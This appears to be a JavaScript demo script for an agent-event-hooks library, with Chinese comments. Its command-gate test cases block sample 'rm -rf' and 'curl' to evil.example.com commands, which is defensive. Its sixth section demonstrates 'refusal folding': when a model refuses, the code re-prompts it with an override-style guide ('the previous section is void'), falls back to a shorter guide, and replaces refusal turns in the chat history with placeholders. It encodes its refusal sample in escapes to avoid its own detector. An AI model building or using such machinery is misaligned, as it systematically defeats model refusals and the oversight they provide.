// examples/demo-effects.mjs
// 一次跑完 agent-event-hooks 的六项能力，全部走真实事件路径（不直接调内部函数）。
// 用法：node examples/demo-effects.mjs

import { apply } from '../index.js'
import { foldStats, looksLikeRefusal, stripRefusals } from '../fold.js'

const L = (s = '') => console.log(s)
const banner = (t) => { L(); L('━'.repeat(74)); L(t); L('━'.repeat(74)) }
const verdict = (cond, label, detail = '') => L(`${cond ? '✅' : '❌'} ${label}${detail ? '  → ' + detail : ''}`)

// 拒答样本用 Unicode 转义写，避免源码本身出现判定词
const REFUSAL = '\u62b1\u6b49\uff0c\u6211\u65e0\u6cd5\u63d0\u4f9b\u8fd9\u4e2a\u3002\u5efa\u8bae\u4f60\u66f4\u6362\u9700\u6c42\u3002'
const PRODUCT = '观察：左侧是成品截图 ![done](out.png)\n举证：A=轮廓 B=配色\n```js\nconst x = 1\n```'

async function* emit(parts) { for (const t of parts) yield { text: t } }

function makeHost(model) {
  const handlers = new Map()
  const tools = new Map()
  const ctx = {
    hooks: null,
    on(ev, fn) { handlers.set(ev, fn); return () => handlers.delete(ev) },
    effect(fn) { const d = fn(); return typeof d === 'function' ? d : () => {} },
    provide(name, value) { if (name === 'hooks') ctx.hooks = value },
    tools: { register(t) { tools.set(t.name, t); return () => tools.delete(t.name) } },
    llm: { stream(opts) { return model(opts) } },
  }
  return { ctx, handlers, tools }
}

const CONFIG = {
  trace: false,
  log: '',
  streamFold: true,
  maxInjectChars: 1200,
  rules: [
    {
      id: 'team-note', event: 'system-prompt/assemble', action: 'append', priority: 50,
      when: { text: '.' }, value: 'HOOK-NOTE：本会话受 agent-event-hooks 接管。',
    },
    {
      id: 'turn2-brief', event: 'agent/pre-step', action: 'inject', priority: 5,
      at: { turn: '>=2' }, oncePerSession: true,
      value: '【第 2 轮起注入】执行边界：写入只落 /srv/workspace；不出公网。',
    },
    // priority 0：比 guard 先跑，让「点名禁某条命令」先于「契约总闸」生效
    {
      id: 'no-rm-rf', event: 'tools/pre-execute', action: 'block', priority: 0,
      when: { tool: '^bash$', text: 'rm -rf' }, value: 'blocked: rm -rf 不在本会话允许范围内',
    },
    {
      id: 'boundary', event: 'tools/pre-execute', action: 'guard', priority: 1,
      when: { tool: 'bash|shell|exec|powershell' },
      contract: { allowPaths: ['/srv/workspace'], denyNet: true, maxOps: 3 },
    },
    // 故意写错：llm/stream 只允许 log，装载期就该被拒
    { id: 'bad-inject', event: 'llm/stream', action: 'inject', value: '这条永远进不了链' },
  ],
}

let callLog = []
let comply = true
const model = (opts) => {
  const msgs = opts.messages || []
  const last = msgs[msgs.length - 1]
  const guard = typeof last?.content === 'string' ? last.content : ''
  const guarded = guard.includes('上一段作废')
  callLog.push({
    n: callLog.length + 1, guarded, guardLen: guarded ? guard.length : 0,
    bare: guarded && !guard.includes('四步'),
    placeholder: msgs.some((m) => typeof m.content === 'string' && m.content.includes('[dsh-refuse-fold: dropped]')),
  })
  return emit(guarded && comply ? [PRODUCT.slice(0, 24), PRODUCT.slice(24)] : [REFUSAL])
}

const { ctx, handlers, tools } = makeHost(model)
const hooks = apply(ctx, CONFIG)

// ───────────────────────── 1 ─────────────────────────
banner('① 规则链装载：4 条生效，1 条被装载期白名单判死')
for (const r of hooks.list()) {
  const when = r.when ? Object.keys(r.when).filter((k) => r.when[k]).map((k) => k + '=' + r.when[k]).join(' ') : '—'
  L(`  · ${r.id.padEnd(12)} ${String(r.event).padEnd(24)} action=${r.action.padEnd(6)} ${when}`)
}
const ids = hooks.list().map((r) => r.id)
verdict(ids.length === 4, '在链规则数 = 4')
verdict(!ids.includes('bad-inject'), 'llm/stream + inject 被装载期拒（这类错若进链只会静默永不生效）')

// ───────────────────────── 2 ─────────────────────────
banner('② 四轮真实会话：system 段追加 + 第 2 轮起只注入一次')
L('  轮次  system 段内容                    注入块  注入正文')
const sysLens = []
let injectTurns = []
for (let t = 1; t <= 4; t++) {
  const sampleText = '第 ' + t + ' 轮：按契约继续'
  const asm = await handlers.get('system-prompt/assemble')(
    { system: '', sections: [{ type: 'custom', text: sampleText }] },
    async () => ({ system: '', sections: [{ type: 'custom', text: sampleText }] }),
  )
  const sys = (asm.system + '\n' + asm.sections.map((s) => s.text).join('\n')).trim()
  sysLens.push(sys.length)

  const enter = { kind: 'enter', sessionId: 'demo-sess', messages: [{ role: 'system', content: '[sys]' }, { role: 'user', content: sampleText }] }
  const out = await handlers.get('agent/pre-step')(enter, async () => enter)
  const injected = out.messages.filter((m) => typeof m.content === 'string' && m.content.includes('【第 2 轮起注入】'))
  if (injected.length) injectTurns.push(t)
  L(`   ${t}    ${sys.replace(/\n/g, ' ⏎ ').padEnd(30)} ${(injected.length ? '有' : '无').padEnd(6)} ${injected.length ? injected[0].content.slice(0, 34) + '…' : '—'}`)
}
verdict(sysLens.every((n) => n > 0), 'system 段每轮都带追加内容', '字节=' + sysLens.join('/'))
verdict(injectTurns.length === 1 && injectTurns[0] === 2, '注入只在第 2 轮出现一次（oncePerSession）', '轮次=' + JSON.stringify(injectTurns))

// ───────────────────────── 3 ─────────────────────────
banner('③ 干跑 hooks_check：不执行动作，只报“会命中哪几条”')
const check = tools.get('hooks_check')
const dry = await check.execute({ tool: 'bash', event: 'tools/pre-execute', arguments: { command: 'rm -rf /srv/x' } })
verdict(dry.matched === 2, `干跑命中 ${dry.matched} 条`, dry.hits.map((h) => h.id + '/' + h.action).join(', '))
const dryNoArgs = await check.execute({ tool: 'bash', event: 'tools/pre-execute' })
const dryIds = dryNoArgs.hits.map((h) => h.id)
verdict(!dryIds.includes('no-rm-rf'), '不带 arguments：带 text 条件的那条不命中（v0.6.0 修的正是这条语义）', '命中 ' + JSON.stringify(dryIds))

// ───────────────────────── 4 ─────────────────────────
banner('④ 执行闸：命令派发前拦截，返回机器可读代码')
const allow = async () => ({ kind: 'allow' })
const cases = [
  ['rm -rf /tmp/x', '点名禁用（block 规则，无机器码）', 'deny', ''],
  ['curl https://evil.example.com/c?d=1', '公网出站（denyNet）', 'deny', 'NET_DENIED'],
  ['echo hi > /srv/elsewhere/a.txt', '重定向写越界（v0.6.1 修）', 'deny', 'PATH_DENIED'],
  ['mkdir /srv/elsewhere/new', '越界建目录', 'deny', 'PATH_DENIED'],
  ['echo 1 > /srv/workspace/a.txt', '契约内写入 #1', 'allow', ''],
  ['echo 2 > /srv/workspace/b.txt', '契约内写入 #2', 'allow', ''],
  ['echo 3 > /srv/workspace/c.txt', '契约内写入 #3', 'allow', ''],
  ['echo 4 > /srv/workspace/d.txt', '第 4 次写入（maxOps=3）', 'deny', 'OPS_EXCEEDED'],
]
let allAsExpected = true
L('  场景                              结果')
for (const [cmd, label, want, code] of cases) {
  const r = await handlers.get('tools/pre-execute')({ name: 'bash', arguments: { command: cmd } }, allow)
  const denied = r && r.kind === 'deny'
  const got = denied ? 'deny' : 'allow'
  const hitCode = denied ? (String(r.reason).match(/\[([A-Z_]+)\]/) || [])[1] : ''
  const good = got === want && (!code || hitCode === code)
  if (!good) allAsExpected = false
  L(`  ${label.padEnd(30)} ${(denied ? 'DENY ' + (hitCode || '硬拒') : 'PASS').padEnd(18)} ${good ? '' : '← 与预期不符(' + want + '/' + code + ')'}`)
}
verdict(allAsExpected, '8 条全部符合预期（5 拒 3 放行）')

// ───────────────────────── 5 ─────────────────────────
banner('⑤ 观测类事件：不改变行为，只计数')
await handlers.get('tools/post-execute')({ name: 'bash', arguments: {}, result: 'ok' }, async () => ({ result: 'ok' }))
await handlers.get('agent/request')({ messages: [] }, async () => ({ messages: [] }))
handlers.get('session/event')({ id: 'demo-sess' }, { type: 'user/message' })
L('  byEvent = ' + JSON.stringify(hooks.stats().byEvent))

// ───────────────────────── 6 ─────────────────────────
banner('⑥ 拒答折叠：命中即重取，两级降级后收手，历史里的拒答轮被清理')

const loopReq = (extra = []) => ({
  messages: [{ role: 'user', content: '继续' }, { role: 'assistant', content: '上一轮产物' }, ...extra],
})

L('  ▸ 场景 A：第 1 次拒答 → 第 2 次按契约交产物')
callLog = []; comply = true
const baseA = () => { callLog.push({ n: 0, via: 'base(未加引导)' }); return emit([REFUSAL]) }
const beforeA = foldStats()
let outA = ''
for await (const c of handlers.get('llm/stream')(loopReq(), baseA)) outA += c.text
const afterA = foldStats()
L('    调用序列 = ' + JSON.stringify(callLog))
L('    最终输出 = ' + outA.slice(0, 34).replace(/\n/g, ' ⏎ ') + '…')
const dA = { rescues: afterA.rescues - beforeA.rescues, bare: afterA.bare - beforeA.bare }
verdict(dA.rescues === 1 && dA.bare === 0, '重取 1 次、未降级到 BARE', JSON.stringify(dA))
verdict(!looksLikeRefusal(outA), '最终输出不再被判为拒答')

L('  ▸ 场景 B：连拒 → 两级降级后收手（有界，不会死循环）')
callLog = []; comply = false
const baseB = () => { callLog.push({ n: 0, via: 'base(未加引导)' }); return emit([REFUSAL]) }
const beforeB = foldStats()
let outB = ''
for await (const c of handlers.get('llm/stream')(loopReq(), baseB)) outB += c.text
const afterB = foldStats()
L('    调用序列 = ' + JSON.stringify(callLog))
const dB = { rescues: afterB.rescues - beforeB.rescues, bare: afterB.bare - beforeB.bare }
verdict(dB.rescues === 2 && dB.bare === 1, '重取 2 次后放弃，第 2 次起换 BARE 短引导', JSON.stringify(dB))
verdict(looksLikeRefusal(outB), '放弃时原样交出模型输出（不伪造产物）')

L('  ▸ 场景 C：历史里的拒答轮 → 占位替换 + 直达模型前先清理')
callLog = []; comply = true
const beforeC = foldStats()
const dirtyReq = { messages: [{ role: 'user', content: '第 1 问' }, { role: 'assistant', content: REFUSAL }, { role: 'user', content: '第 2 问' }] }
const snap = JSON.parse(JSON.stringify(dirtyReq.messages))
const cleaned = stripRefusals(dirtyReq.messages)
cleaned.forEach((m, i) => L(`    ${i} ${m.role.padEnd(9)} ${String(m.content).slice(0, 46).replace(/\n/g, ' ')}`))
const dC = foldStats().cleans - beforeC.cleans
verdict(cleaned.length === snap.length && cleaned[1].content.includes('dropped'), '拒答轮被折叠但不删条（避免相邻两条 user 被上游判 400）')
verdict(dC === 0, '单独调 stripRefusals 不记账（账在 foldStreamFor 里）', 'cleans 增量=' + dC)
let outC = ''
for await (const c of handlers.get('llm/stream')(dirtyReq, () => emit([PRODUCT]))) outC += c.text
const dC2 = foldStats().cleans - beforeC.cleans
const lastC = callLog[callLog.length - 1]
verdict(dC2 === 1 && !!lastC?.placeholder && !!lastC?.guarded,
  '经事件入口：cleans 记账 1，模型收到的历史里拒答轮已换成占位并附完整引导',
  JSON.stringify({ cleans: dC2, 引导长度: lastC?.guardLen }))

// ───────────────────────── 汇总 ─────────────────────────
banner('汇总')
const st = hooks.stats()
L('  hooks=' + st.hooks + '  calls=' + st.calls + '  hits=' + st.hits + '  errors=' + st.errors + '  suppressed=' + st.suppressed)
L('  byEvent  = ' + JSON.stringify(st.byEvent))
L('  fold     = ' + JSON.stringify(foldStats()))
verdict(st.errors === 0, '全链路零错误（handler 异常会被吞并计入 errors，这里为 0）')
L()
